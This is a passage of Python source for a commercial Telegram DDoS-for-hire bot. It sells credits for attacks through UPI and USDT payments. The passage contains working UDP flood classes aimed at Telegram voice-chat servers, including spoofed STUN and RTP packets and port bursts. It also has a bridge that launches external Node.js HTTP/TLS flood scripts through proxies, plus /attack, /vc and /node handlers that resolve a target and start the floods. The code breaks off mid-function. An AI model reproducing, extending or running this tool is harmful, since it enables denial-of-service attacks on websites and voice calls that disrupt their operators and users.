    def dump(self):
        rows, names = [], [L.name for L in (VC_LAYERS if self.url == "vc" else ALL_LAYERS)]
        for i, (tot, pps, err) in self.snapshot.items():
            group = names[i::ATTACK_PROCESSES]
            rows.append((f"P{i}:" + ",".join(group[:3])[:16], tot, pps, err))
        return rows

# ==============================================================================
#  6. ATTACK ENGINE B — TELEGRAM VOICE CHAT (VC MASSACRE)
# ==============================================================================
class VoiceUDP_RAW(Layer):
    name = "VC_UDP_RAW"; proto = "udp"; weight = 4.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = os.urandom(1400)
    def loop(self):
        self.s.sendto(self.pay, (self.ip, self.port)); self._tick()

class VoiceUDP_STUN(Layer):
    name = "VC_STUN"; proto = "udp"; weight = 3.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = struct.pack(">HHI", 0x0001, 0, 0x2112A442) + os.urandom(20)
    def loop(self):
        self.s.sendto(self.pay, (self.ip, self.port)); self._tick()

class VoiceUDP_RTP(Layer):
    name = "VC_RTP"; proto = "udp"; weight = 3.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.seq = random.randint(0, 65535)
    def loop(self):
        self.seq = (self.seq + 1) & 0xFFFF
        hdr = struct.pack(">BBHII", 0x80, 0x6F, self.seq, random.randint(0, 2**32-1),
                          random.randint(0, 0xFFFFFFFF))
        self.s.sendto(hdr + os.urandom(1200), (self.ip, self.port)); self._tick()

class VoiceUDP_BURST(Layer):
    name = "VC_BURST"; proto = "udp"; weight = 3.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = os.urandom(1400)
    def loop(self):
        for _ in range(16):
            self.s.sendto(self.pay, (self.ip, random.choice(VC_PORTS))); self._tick()

class VoiceTCP_FALLBACK(Layer):
    name = "VC_TCP_FB"; proto = "tcp"; weight = 2.0
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(2)
            s.connect((self.ip, self.port)); s.send(os.urandom(512)); s.close(); self._tick()
        except Exception: self._er()

VC_LAYERS = [VoiceUDP_RAW, VoiceUDP_STUN, VoiceUDP_RTP, VoiceUDP_BURST, VoiceTCP_FALLBACK]

# ==============================================================================
#  7. ATTACK ENGINE C — NODE / C2 BRIDGE (optional)
# ==============================================================================
NODE_METHODS = {
    "Kill": [
        ("methods/H2CA.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/HDRH2.js", "{t} {sec} 10 100 true"),
        ("phoenix/tlsv2.js", "{t} {sec} 8 3"),
        ("phoenix/sky.js", "{t} {sec} 100 10 proxy.txt"),
    ],
    "Phoenix": [
        ("methods/HTTP.js", "{t} {sec}"),
        ("methods/HTTPS.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/HTTPX.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/BLAST.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/MIXMAX.js", "{t} {sec} 100 10 proxy.txt"),
    ],
    "Exorcist": [
        ("methods/TLS.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/R2.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/RAND.js", "{t} {sec}"),
        ("methods/BLAST.js", "{t} {sec} 100 10 proxy.txt"),
    ],
    "Blaze": [
        ("methods/H2CA.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/HDRH2.js", "{t} {sec} 10 100 true"),
        ("methods/H2F3.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/HTTP.js", "{t} {sec}"),
        ("methods/TLS.js", "{t} {sec} 100 10 proxy.txt"),
    ],
    "Ultimate": [
        ("methods/H2CA.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/pidoras.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/browser.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/Cloudflare.js", "{t} {sec} 100"),
        ("methods/HTTP-RAW.js", "{t} {sec} 100 10 proxy.txt"),
    ],
    "Exercist": [
        ("methods/novaria.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/pidoras.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/flood.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/CBROWSER.js", "{t} {sec} 100 10 proxy.txt"),
        ("methods/TLS-BYPASS.js", "{t} {sec} 100 10 proxy.txt"),
    ],
}

class NodeEngine:
    """c2/ folder me node scripts chala ke attack karta hai."""
    def __init__(self, method, target, sec):
        self.method, self.target, self.sec = method, target, sec
        self.t0 = time.time()
        self.procs = []
        self.proxy_file = os.path.join(C2_DIR, "proxy.txt")
        self._launch()
    def _launch(self):
        if not os.path.isdir(C2_DIR):
            return
        if not os.path.exists(self.proxy_file):
            for alt in ("proxy.txt", "methods/proxy.txt", "lib/cache/proxy.txt"):
                p = os.path.join(C2_DIR, alt)
                if os.path.exists(p):
                    self.proxy_file = p; break
        for script, fmt in NODE_METHODS.get(self.method, NODE_METHODS["Kill"]):
            path = os.path.join(C2_DIR, script)
            if not os.path.exists(path):
                continue
            args = fmt.format(t=self.target, sec=self.sec)
            try:
                p = subprocess.Popen(["node", script] + args.split(),
                                     cwd=C2_DIR,
                                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                self.procs.append(p)
            except Exception:
                pass
    def elapsed(self): return time.time() - self.t0
    def alive(self): return self.elapsed() < self.sec and any(p.poll() is None for p in self.procs)
    def stop(self):
        for p in self.procs:
            try: p.terminate()
            except Exception: pass
    def totals(self):
        return (len(self.procs), len([p for p in self.procs if p.poll() is None]), 0)

# ==============================================================================
#  8. RICH CARDS  (slideshow + quotes + buttons)
# ==============================================================================
def _slideshow_html(imgs, caption="Swipe karo →"):
    imgs = [i for i in imgs if isinstance(i, str) and i.strip()]
    if not imgs:
        return ""
    slides = "".join('<img src="%s"/>' % i for i in imgs[:6])
    return ('<tg-slideshow>%s<figcaption>%s</figcaption></tg-slideshow>'
            % (slides, caption))

SLIDESHOW_IMGS = [
    "https://picsum.photos/seed/jexxy1/900/600",
    "https://picsum.photos/seed/jexxy2/900/600",
    "https://picsum.photos/seed/jexxy3/900/600",
]

def card_main(uid=None):
    bal = credits_of(uid) if uid else FREE_CREDITS
    h = "<h2>⚡ %s — <a href=\"https://t.me/%s\"><u>v10</u></a></h2>" % (BOT_NAME, OWNER.lstrip("@"))
    h += _slideshow_html(SLIDESHOW_IMGS, "3 sliders · swipe karo")
    h += "<blockquote>Ek hi file, poora arsenaal — 19 layers, VC massacre, Node C2 bridge.<cite>%s</cite></blockquote>" % DEV
    h += '<p>💳 <b>Credits</b> — %d bache</p>' % bal
    h += ("<blockquote expandable>Ye bot aapke hi <b>Developer / Owner</b> ke naam se chalta hai. "
          "Attack chahiye to niche <b>🚀 Attack</b> dabao, ya seedha <code>/attack target.com</code> likho. "
          "19 python layers + 5 voice-chat layers + 6 node method sets. Sab ek jagah.</blockquote>")
    h += '<p>⚡ <b>Engine</b> — %d process × %d workers/layer</p>' % (ATTACK_PROCESSES, WORKERS_PER_LAYER)
    h += '<p>💀 <b>VC</b> — %d ports (50000–50100)</p>' % len(VC_PORTS)
    h += '<p>🛡 <b>Node C2</b> — %s</p>' % ("mounted ✅" if os.path.isdir(C2_DIR) else "optional (c2/ rakho)")
    h += '<p>👑 <b>Owner</b> %s · <b>Dev</b> %s</p>' % (OWNER, DEV)
    h += ('<blockquote expandable><b>Credits</b> me kaam: attack %d · vc %d · node %d.<br/>'
          'Khatam ho gaye? <b>👥 Invite</b> se +%d credits, ya <b>🛒 Plans</b> se UPI / USDT se kharido.</blockquote>'
          % (COST_ATTACK, COST_VC, COST_NODE, REF_BONUS))
    if USE_INLINE_BTNS:
        tgt = urlencode({"u": "https://t.me/%s" % OWNER.lstrip("@")}, safe=":/")
        h += ('<tg-button-row>'
              '<tg-button type="callback_data" data="start_atk" style="primary">🚀 Attack</tg-button>'
              '<tg-button type="callback_data" data="vc_menu" style="danger">💀 VC</tg-button>'
              '<tg-button type="url" url="%s" style="success">👑 Owner</tg-button>'
              '</tg-button-row>' % tgt)
    return h

def card_ports(ip, host, ports):
    return ("<h3>✅ <b>Target resolved</b></h3>"
            "<p>Host <code>%s</code></p>"
            "<p>IP <code>%s</code></p>"
            "<p>Open ports <code>%s</code></p>"
            "<blockquote>Port chuno ↓</blockquote>"
            % (host, ip, ", ".join(map(str, ports or [80]))))

def card_dur(ip, port, host):
    return ("<h3>⏱ <b>Duration</b></h3>"
            "<p>Target <code>%s</code> → <code>%s:%s</code></p>"
            "<blockquote>Kitni der udana hai?</blockquote>" % (host, ip, port))

def card_layers(ip, port, host, dur):
    return ("<h3>🔥 <b>Layer set</b></h3>"
            "<p>Target <code>%s:%s</code> · <code>%ss</code></p>"
            "<p>Python layers default hai. Node sets tabhi chalenge jab <code>c2/</code> folder ho.</p>"
            % (ip, port, dur))

def card_running(e):
    tot, pps, err = e.totals()
    el = int(e.elapsed()); pct = min(100, int(100 * el / max(1, e.dur)))
    bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
    rows = sorted(e.dump(), key=lambda r: -r[2])[:6]
    top = "".join("<p><b>%s</b> <code>%7d pps</code></p>" % (n, p) for n, c, p, er in rows)
    return ("<h2>⚡ <b>ATTACK LIVE</b></h2>"
            "<p>Target <code>%s:%s</code></p>"
            "<p>Elapsed <b>%ss</b> / %ss</p>"
            "<p><code>[%s] %d%%</code></p>"
            "<p>Total <b>%s</b> · PPS <b>%s</b> · Errors <b>%s</b></p>"
            "<p><b>Processes</b></p>%s"
            % (e.ip, e.port, el, e.dur, bar, pct, format(tot, ","), format(pps, ","),
               format(err, ","), top))

def card_vc(ip, port, sec, el=None, pps=None, tot=None):
    if el is not None:
        pct = min(100, int(100 * el / max(1, sec)))
        bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
        head = "<h3>💀 <b>VC MASSACRE LIVE</b></h3><p><code>%s</code> · %ss / %ss</p>" % (ip, el, sec)
        body = "<p><code>[%s] %d%%</code></p><p>threads <b>%s</b> · total <b>%s</b></p>" % (bar, pct, tot, format(pps or 0, ","))
    else:
        head = "<h3>💀 <b>VC MASSACRE</b></h3><p>Voice DC target <code>%s:%s</code></p>" % (ip, port)
        body = "<p>Ports <code>%d–%d</code></p>" % (VC_PORTS[0], VC_PORTS[-1])
    return head + body + "<blockquote>STUN + RTP + raw UDP burst<cite>%s</cite></blockquote>" % DEV


def card_credits(uid):
    c = db()
    r = c.execute("SELECT credits, spent, ref_count, hits FROM users WHERE uid=?", (uid,)).fetchone() or (0,0,0,0)
    c.close()
    return ("<h3>⚡ <b>Credit Wallet</b></h3>"
            "<p>💳 <b>Balance</b> — <b>%d</b> credits</p>"
            "<p>🔥 <b>Spent</b> — %d · 🎯 <b>Hits</b> — %d</p>"
            "<p>👥 <b>Invites</b> — %d (har invite pe +%d)</p>"
            "<blockquote>Attack %d · VC %d · Node %d credits per run.</blockquote>"
            % (int(r[0] or 0), int(r[1] or 0), int(r[3] or 0), int(r[2] or 0),
               REF_BONUS, COST_ATTACK, COST_VC, COST_NODE))

def card_plans():
    h = "<h2>💎 <b>JEXXY PLANS</b></h2>"
    h += "<blockquote>Sasta, seedha, no drama. UPI ya USDT — jo pasand.</blockquote>"
    for k, (title, inr, usdt, cred, note) in PLANS.items():
        h += ("<p>💠 <b>%s</b><br/>₹<b>%d</b> INR　·　<b>%.2f</b> USDT<br/>"
              "<code>%d credits</code> — %s</p>" % (title, inr, usdt, cred, note))
    h += ("<blockquote expandable>1 credit = 1 credit? Nahi. "
          "Attack = %d, VC = %d, Node = %d credits. "
          "Credits kabhi expire nahi hote.</blockquote>" % (COST_ATTACK, COST_VC, COST_NODE))
    return h

def card_plans_short():
    rows = "".join("💠 <b>%s</b> — ₹%d / %.2f USDT — <b>%d credits</b><br/>" % (t, i, u, c)
                   for k, (t, i, u, c, n) in PLANS.items())
    return "<h3>💎 <b>Plans</b></h3><p>%s</p><blockquote>Neeche se plan chuno ↓</blockquote>" % rows

def card_pay(plan_key, method):
    title, inr, usdt, cred, note = PLANS[plan_key]
    if method == "upi":
        pay = ("<p>💸 <b>Pay ₹%d</b> to UPI:</p>"
               "<p><code>%s</code></p>"
               "<p>🏷 <b>TXN / UTR</b> number copy karo.</p>" % (inr, UPI_ID))
    else:
        pay = ("<p>💸 <b>Send %.2f USDT</b> to Binance UID:</p>"
               "<p><code>%s</code></p>"
               "<p>🏷 <b>Binance TxID</b> copy karo (Order details → TxID).</p>" % (usdt, BINANCE_UID))
    return ("<h3>🧾 <b>Checkout · %s</b></h3>"
            "<p>Plan <b>%s</b> — %d credits</p>%s"
            "<blockquote expandable>Pay karne ke baad <b>📸 Screenshot</b> bhejo aur neeche wale box me "
            "<b>TXN / UTR / TxID</b> likho. Admin verify karega — credits turant aa jayenge.</blockquote>"
            % (title, title, cred, pay))

def card_order(oid, plan_key, amount, method, txn, uid, uname, ts):
    title = PLANS.get(plan_key, (plan_key,))[0]
    return ("<h3>🧾 <b>Order #%d</b> · %s</h3>"
            "<p>👤 %s · <code>%s</code></p>"
            "<p>💰 ₹%d · %s</p>"
            "<p>🏷 TXN <code>%s</code></p>"
            "<p>🕒 %s</p>"
            "<blockquote>Admin decide karega — ✅ approve ya ❌ reject.</blockquote>"
            % (oid, title, uname or "user", uid, amount, method.upper(), txn, _ts(ts)))

def card_invite(uid, uname, ref_count):
    link = "https://t.me/%s?start=ref_%d" % (BOT_NAME_ME(), uid)
    return ("<h3>👥 <b>Invite &amp; Earn</b></h3>"
            "<p>Invite link:</p><p><code>%s</code></p>"
            "<p>👥 <b>%d</b> invites · +%d credits each</p>"
            "<blockquote expandable>Dost link pe click kare, bot start kare — "
            "aapka +%d aur uska +%d credits turant. "
            "Jab bhi credits khatam ho, isi se bhar lo.</blockquote>"
            % (link, ref_count, REF_BONUS, REF_BONUS, REF_JOIN_BONUS))

def card_admin():
    users, creds, spent = stat_users()
    pend_n, pend_amt = stat_orders("pending")
    app_n, app_amt = stat_orders("approved")
    return ("<h2>🛡 <b>ADMIN PANEL</b></h2>"
            "<p>👥 Users <b>%d</b> · ⚡ Credits in market <b>%d</b></p>"
            "<p>⏳ Pending <b>%d</b> · ✅ Approved <b>%d</b></p>"
            "<p>💰 Revenue <b>₹%d</b> (approved)</p>"
            "<blockquote>Sirf admin/owner ke liye. Actions neeche ↓</blockquote>"
            % (users, creds, pend_n, app_n, app_amt))

def card_help():
    return ("<h3>ℹ️ <b>How it works</b></h3>"
            "<p><b>Attack</b>: URL/IP → resolve → port → duration → layer.</p>"
            "<p><b>Commands</b> — <code>/attack target.com</code>, <code>/attack 1.2.3.4 443 120</code>, "
            "<code>/attack target.com 80 90 Phoenix</code> (node set)</p>"
            "<p><code>/vc 1.2.3.4 50000 60</code> — voice chat missile</p>"
            "<p><code>/node Phoenix https://t.com 60</code> — seedha node layer set</p>"
            "<p><code>/stop</code> chal raha attack roko · <code>/status</code> live stats</p>"
            "<p><code>/credits</code> wallet · <code>/plans</code> paise do · <code>/invite</code> free credits · "
            "<code>/admin</code> panel</p>"
            "<blockquote expandable>Rich cards (slideshow/quote/buttons) ke liye Bot API 10.1+ "
            "aur naya Telegram app chahiye. Purane client pe plain message chala jata hai — "
            "bot tootega nahi.</blockquote>")

# OLD_HELP_REMOVED

def _old_card_help_disabled():
    return ("<h3>ℹ️ <b>How it works</b></h3>"
            "<p><b>Attack</b>: URL/IP → resolve → port → duration → layer.</p>"
            "<p><b>Commands</b> — <code>/attack target.com</code>, <code>/attack 1.2.3.4 443 120</code>, "
            "<code>/attack target.com 80 90 Phoenix</code> (node set)</p>"
            "<p><code>/vc 1.2.3.4 50000 60</code> — voice chat missile</p>"
            "<p><code>/node Phoenix https://t.com 60</code> — seedha node layer set</p>"
            "<p><code>/stop</code> chal raha attack roko · <code>/status</code> live stats</p>"
            "<blockquote expandable>Rich cards (slideshow/quote/buttons) ke liye Bot API 10.1+ "
            "aur naya Telegram app chahiye. Purane client pe plain message chala jata hai — "
            "bot tootega nahi.</blockquote>")

# ==============================================================================
#  9. STREAMING + LAUNCH
# ==============================================================================
def _url_for(host):
    return "http://%s" % host if not _is_ip(host) else None

def launch(ip, port, dur, url=None):
    with _STATE_LOCK:
        e = MultiEngine(ip, port, url, dur)
    return e

class VCEngine(MultiEngine):
    """Engine B: sirf VC layers chalata hai."""
    layers = VC_LAYERS
    def __init__(self, ip, port, dur):
        MultiEngine.__init__(self, ip, port, "vc", dur)

def launch_vc(ip, port, dur):
    with _STATE_LOCK:
        e = VCEngine(ip, port, dur)
    return e

def stream_updates(chat_id, uid, e):
    """live edit via rich editMessageText (fallback plain)."""
    last_msg = None
    while e.alive():
        time.sleep(4)
        html = card_running(e)
        if last_msg is None:
            res = send_card(chat_id, html, kb=kb_main())
            if isinstance(res, dict): last_msg = res.get("result", {}).get("message_id")
            elif hasattr(res, "message_id"): last_msg = res.message_id
        else:
            edit_card(chat_id, last_msg, html)
    tot, _, err = e.totals()
    send_card(chat_id,
              "<h3>☠️ <b>Attack finished</b></h3>"
              "<p>Total <b>%s</b> · Errors <b>%s</b></p>"
              "<blockquote>%s ka kaam khatam.</blockquote>" % (format(tot, ","), format(err, ","), DEV),
              kb=kb_main())

def stream_vc(chat_id, uid, e):
    last = None
    while e.alive():
        time.sleep(5)
        tot, pps, err = e.totals()
        html = card_vc(e.ip, e.port, e.dur, int(e.elapsed()), pps, tot)
        if last is None:
            res = send_card(chat_id, html, kb=kb_main())
            if isinstance(res, dict): last = res.get("result", {}).get("message_id")
            elif hasattr(res, "message_id"): last = res.message_id
        else:
            edit_card(chat_id, last, html)
    send_card(chat_id, "<h3>☠️ <b>VC done</b></h3><p>%s ports pair ho gaye.</p>" % len(VC_PORTS), kb=kb_main())

# ==============================================================================
#  10. HANDLERS
# ==============================================================================
def _load_anim(chat_id, uid):
    """Start pe latest-python wala loading animation (edit stream)."""
    frames = ["◢", "◣", "◤", "◥"]
    lines = ["booting python runtime", "loading 19 attack layers", "waking voice-chat engine",
             "connecting node bridge", "armed. launch ready"]
    msg = None
    try:
        msg = bot.send_message(chat_id, "⏳ <b>Loading</b> …", parse_mode="HTML",
                               disable_web_page_preview=True)
    except Exception:
        return None
    for i in range(20):
        sp = frames[i % 4]
        ln = lines[min(len(lines) - 1, i // 4)]
        pct = int((i + 1) * 100 / 20)
        bar = "█" * (pct // 8) + "░" * (12 - pct // 8)
        body = ("<blockquote><b>⟪ JEXXY BOOT ⟫</b> %s\n<code>[%s] %d%%</code>\n<code>%s…</code></blockquote>"
                % (sp, bar, pct, ln))
        try: bot.edit_message_text(body, chat_id, msg.message_id, parse_mode="HTML")
        except Exception: pass
        time.sleep(0.35)
    return msg

def _send_welcome_video(chat_id):
    if not WELCOME_VIDEO:
        return None
    try:
        if os.path.isfile(WELCOME_VIDEO):
            v = open(WELCOME_VIDEO, "rb")
        else:
            v = WELCOME_VIDEO
        return bot.send_video(chat_id, v, caption=WELCOME_CAPTION,
                              parse_mode="HTML", supports_streaming=True)
    except Exception as e:
        print("welcome video fail:", e)
        return None

@bot.message_handler(commands=['start'])
def cmd_start(m):
    react(m)
    parts = (m.text or "").split()
    ref_by = 0
    if len(parts) > 1 and parts[1].startswith("ref_"):
        try: ref_by = int(parts[1][4:])
        except Exception: ref_by = 0
    # new user? pehle check
    c = db(); had = c.execute("SELECT 1 FROM users WHERE uid=?", (m.from_user.id,)).fetchone(); c.close()
    user_touch(m.from_user.id, m.from_user.username or "", ref_by)
    # ---- loading animation + spoiler video ----
    _load_anim(m.chat.id, m.from_user.id)
    _send_welcome_video(m.chat.id)
    # ---- rich main card ----
    send_card(m.chat.id, card_main(m.from_user.id), kb=kb_main(m.from_user.id),
              reply_to=m.message_id)
    if not had:
        extra = "🎁 <b>%d free credits</b> welcome gift me daal diye hain!" % FREE_CREDITS
        if ref_by:
            extra += "\n👥 Aapko <b>%s</b> ne bulaya — +%d bonus credits." % (REF_JOIN_BONUS, REF_JOIN_BONUS)
        q("✅ <b>Welcome to JEXXY NOIR!</b>\n" + extra, m)
    if ref_by and ref_by != m.from_user.id:
        try:
            q("👥 <b>+%d credits</b> — kisi ne aapke invite link se join kiya." % REF_BONUS, m)
        except Exception:
            pass

@bot.message_handler(commands=['help'])
def cmd_help(m):
    react(m)
    send_card(m.chat.id, card_help(), kb=kb_main(), reply_to=m.message_id)

@bot.message_handler(commands=['owner', 'dev', 'devs'])
def cmd_owner(m):
    react(m)
    uid = m.from_user.id
    body = ("<h3>👑 <b>JEXXY</b></h3>"
            "<p>Developer: <b>%s</b></p>"
            "<p>Owner: <b>%s</b></p>"
            "<blockquote>Do hi naam — dono main.</blockquote>" % (DEV, OWNER))
    if is_owner(uid):
        # /owner add <uid> | /owner del <uid> | /owner list
        args = (m.text or "").split()[1:]
        if args and args[0] == "add" and len(args) > 1 and args[1].isdigit():
            add_admin(int(args[1])); body += "<p>✅ Admin add: <code>%s</code></p>" % args[1]
        elif args and args[0] == "del" and len(args) > 1 and args[1].isdigit():
            del_admin(int(args[1])); body += "<p>🗑 Admin removed: <code>%s</code></p>" % args[1]
        elif args and args[0] == "list":
            al = admin_list()
            body += "<p><b>Admins:</b> %s</p>" % (", ".join(str(a[0]) for a in al) or "none")
        else:
            body += ("<blockquote expandable>Owner commands:<br/>"
                     "<code>/owner add &lt;uid&gt;</code><br/>"
                     "<code>/owner del &lt;uid&gt;</code><br/>"
                     "<code>/owner list</code></blockquote>")
    send_card(m.chat.id, body, kb=kb_main(uid), reply_to=m.message_id)

@bot.message_handler(commands=['admin'])
def cmd_admin(m):
    react(m)
    if not is_admin(m.from_user.id):
        return q("⛔ <b>Access denied.</b>\nSirf admin / owner.\n"
                 "ID: <code>%s</code> — owner se bol do add kar de." % m.from_user.id, m)
    send_card(m.chat.id, card_admin(), kb=kb_admin_menu(), reply_to=m.message_id)

@bot.message_handler(commands=['credits', 'credit', 'bal', 'balance'])
def cmd_credits(m):
    react(m); user_touch(m.from_user.id, m.from_user.username or "")
    q(card_credits(m.from_user.id), m, kb=kb_main(m.from_user.id))

@bot.message_handler(commands=['plans', 'plan', 'buy', 'price', 'pricing'])
def cmd_plans(m):
    react(m); user_touch(m.from_user.id, m.from_user.username or "")
    q(card_plans_short(), m, kb=kb_plans())

@bot.message_handler(commands=['invite', 'ref', 'refer'])
def cmd_invite(m):
    react(m); user_touch(m.from_user.id, m.from_user.username or "")
    c = db(); r = c.execute("SELECT ref_count FROM users WHERE uid=?", (m.from_user.id,)).fetchone(); c.close()
    q(card_invite(m.from_user.id, m.from_user.username or "user", int(r[0] if r else 0)),
      m, kb=kb_main(m.from_user.id))

@bot.message_handler(commands=['pay', 'payment'])
def cmd_pay(m):
    react(m); user_touch(m.from_user.id, m.from_user.username or "")
    q(card_plans_short(), m, kb=kb_plans())

@bot.message_handler(commands=['attack', 'atk'])
def cmd_attack(m):
    parts = (m.text or "").split()[1:]
    if not parts:
        return q("Usage: <code>/attack target.com [port] [seconds] [NodeSet]</code>", m)
    ip, host, port = resolve(parts[0])
    if not ip:
        return q("❌ Resolve fail: <code>%s</code>" % parts[0], m)
    port = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else (port or 80)
    dur = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 60
    dur = max(5, min(MAX_DURATION, dur))
    node_set = None
    for p in parts:
        if p in LAYER_SETS:
            node_set = p
    if not is_admin(m.from_user.id) and not spend_credits(m.from_user.id, COST_ATTACK):
        return q("💸 <b>Credits khatam!</b>\nAttack ke liye <b>%d credits</b> chahiye.\n"
                 "👥 <b>/invite</b> se +%d free, ya 🛒 <b>/plans</b> se kharido."
                 % (COST_ATTACK, REF_BONUS), m, kb=kb_main(m.from_user.id))
    user_hit(m.from_user.id)
    if node_set and os.path.isdir(C2_DIR):
        e = NodeEngine(node_set, "http://%s" % host if not _is_ip(host) else host, dur)
        with _STATE_LOCK: _STATE[m.from_user.id] = e
        send_card(m.chat.id,
                  "<h3>🔥 <b>Node engine</b></h3><p>Set <b>%s</b> · %ss</p><p>target <code>%s</code></p>"
                  % (node_set, dur, host), kb=kb_main(), reply_to=m.message_id)
        return
    e = launch(ip, port, dur, _url_for(host))
    with _STATE_LOCK: _STATE[m.from_user.id] = e
    send_card(m.chat.id, card_running(e), kb=kb_main(), reply_to=m.message_id)
    threading.Thread(target=stream_updates, args=(m.chat.id, m.from_user.id, e), daemon=True).start()

@bot.message_handler(commands=['vc'])
def cmd_vc(m):
    parts = (m.text or "").split()[1:]
    if not parts:
        return q("Usage: <code>/vc ip-or-host [port] [seconds]</code>", m)
    ip, host, _ = resolve(parts[0])
    if not ip:
        return q("❌ Resolve fail: <code>%s</code>" % parts[0], m)
    port = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 50000
    dur = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 60
    dur = max(5, min(MAX_DURATION, dur))
    if not is_admin(m.from_user.id) and not spend_credits(m.from_user.id, COST_VC):
        return q("💸 <b>Credits khatam!</b>\nVC ke liye <b>%d credits</b> chahiye.\n"
                 "👥 <b>/invite</b> se +%d free, ya 🛒 <b>/plans</b> se kharido."
                 % (COST_VC, REF_BONUS), m, kb=kb_main(m.from_user.id))
    user_hit(m.from_user.id)
    e = launch_vc(ip, port, dur)
    with _STATE_LOCK: _STATE[m.from_user.id] = e
    send_card(m.chat.id, card_vc(ip, port, dur), kb=kb_main(), reply_to=m.message_id)
    threading.Thread(target=stream_vc, args=(m.chat.id, m.from_user.id, e), daemon=True).start()

@bot.message_handler(commands=['node'])
def cmd_node(m):
    parts = (m.text or "").split()[1:]
    if len(parts) < 3:
        return q("Usage: <code>/node &lt;Kill|Phoenix|Exorcist|Blaze|Ultimate|Exercist&gt; &lt;url&gt; &lt;sec&gt;</code>", m)
    node_set, target, sec = parts[0], parts[1], int(parts[2]) if parts[2].isdigit() else 60
    if not os.path.isdir(C2_DIR):
        return q("⚠️ <code>c2/</code> folder nahi mila — Node engine skip.", m)
    if not is_admin(m.from_user.id) and not spend_credits(m.from_user.id, COST_NODE):
        return q("💸 <b>Credits khatam!</b> Node ke liye <b>%d credits</b>." % COST_NODE, m)
    e = NodeEngine(node_set, target, sec)
    with _STATE_LOCK: _STATE[m.from_user.id] = e
    send_card(m.chat.id,
              "<h3>🔥 <b>Node engine</b></h3><p>Set <b>%s</b></p><p>Target <code>%s</code> · %ss</p>"
              % (node_set, target, sec), kb=kb_main(), reply_to=m.message_id)

@bot.message_handler(commands=['stop'])
def cmd_stop(m):
    with _STATE_LOCK:
        e = _STATE.pop(m.from_user.id, None)
    if not e:
        return q("Koi active attack nahi.", m)
    try: e.stop()
    except Exception: pass
    q("🛑 Rok diya.", m)

@bot.message_handler(commands=['status'])
def cmd_status(m):
    with _STATE_LOCK: e = _STATE.get(m.from_user.id)
    if not e:
        return send_card(m.chat.id,
                         "<h3>📊 <b>Status</b></h3><p>Koi attack live nahi.</p>"
                         "<p>Users: <b>%d</b></p>" % count_users(), kb=kb_main())
    html = card_running(e) if hasattr(e, "dump") else (
        "<h3>📊 <b>Node attack</b></h3><p>alive <b>%s</b> · elapsed %ss</p>"
        % (e.alive(), int(e.elapsed())))
    send_card(m.chat.id, html, kb=kb_main())

# ----- callback queries -----
def _cb(c):
    try: bot.answer_callback_query(c.id)
    except Exception: pass

@bot.callback_query_handler(func=lambda c: c.data == "start_atk")
def cb_start(c):
    _cb(c)
    msg = q("🎯 Send <b>URL</b> / <b>IP</b> (ya <code>host:port</code>):\n"
            "<code>https://example.com</code>\n<code>1.2.3.4</code>", c.message)
    if msg: bot.register_next_step_handler(msg, step_resolve)

@bot.callback_query_handler(func=lambda c: c.data == "help")
def cb_help(c):
    _cb(c); send_card(c.message.chat.id, card_help(), kb=kb_main())

@bot.callback_query_handler(func=lambda c: c.data == "status")
def cb_status(c):
    _cb(c)
    with _STATE_LOCK: e = _STATE.get(c.from_user.id)
    if not e:
        return send_card(c.message.chat.id, "<h3>📊 <b>Status</b></h3><p>Koi attack live nahi.</p>",
                         kb=kb_main())
    send_card(c.message.chat.id, card_running(e) if hasattr(e, "dump") else
              "<h3>📊 <b>Status</b></h3><p>Node attack live.</p>", kb=kb_main())

@bot.callback_query_handler(func=lambda c: c.data == "vc_menu")
def cb_vc(c):
    _cb(c)
    msg = q("💀 Voice chat target bhejo: <code>ip</code> ya <code>ip port seconds</code>\n"
            "Example: <code>149.154.167.51 50000 60</code>", c.message)
    if msg: bot.register_next_step_handler(msg, step_vc_menu)

@bot.callback_query_handler(func=lambda c: c.data.startswith("pc_"))
def cb_custom_port(c):
    _cb(c)
    try: _, ip, host = c.data.split("_", 2)
    except ValueError: return
    msg = q("Port bhejo (1-65535).", c.message)
    if msg: bot.register_next_step_handler(msg, step_custom_port, ip, host)

@bot.callback_query_handler(func=lambda c: c.data.startswith("p_"))
def cb_port(c):
    _cb(c)
    try: _, ip, port, host = c.data.split("_", 3)
    except ValueError: return
    send_card(c.message.chat.id, card_dur(ip, port, host),
              kb=kb_dur(ip, port, host), reply_to=c.message.message_id)

@bot.callback_query_handler(func=lambda c: c.data.startswith("d_"))
def cb_dur(c):
    _cb(c)
    parts = c.data.split("_")
    if len(parts) != 5:
        return
    _, dur, ip, port, host = parts
    dur, port = int(dur), int(port)
    send_card(c.message.chat.id, card_layers(ip, port, host, dur),
              kb=kb_layers(ip, port, host, dur))

@bot.callback_query_handler(func=lambda c: c.data.startswith("L_"))
def cb_layer(c):
    _cb(c)
    parts = c.data.split("_")
    if len(parts) != 5:
        return
    _, node_set, dur, port, ip = parts
    dur, port = int(dur), int(port)
    host = ip
    user_hit(c.from_user.id)
    if node_set in LAYER_SETS and os.path.isdir(C2_DIR):
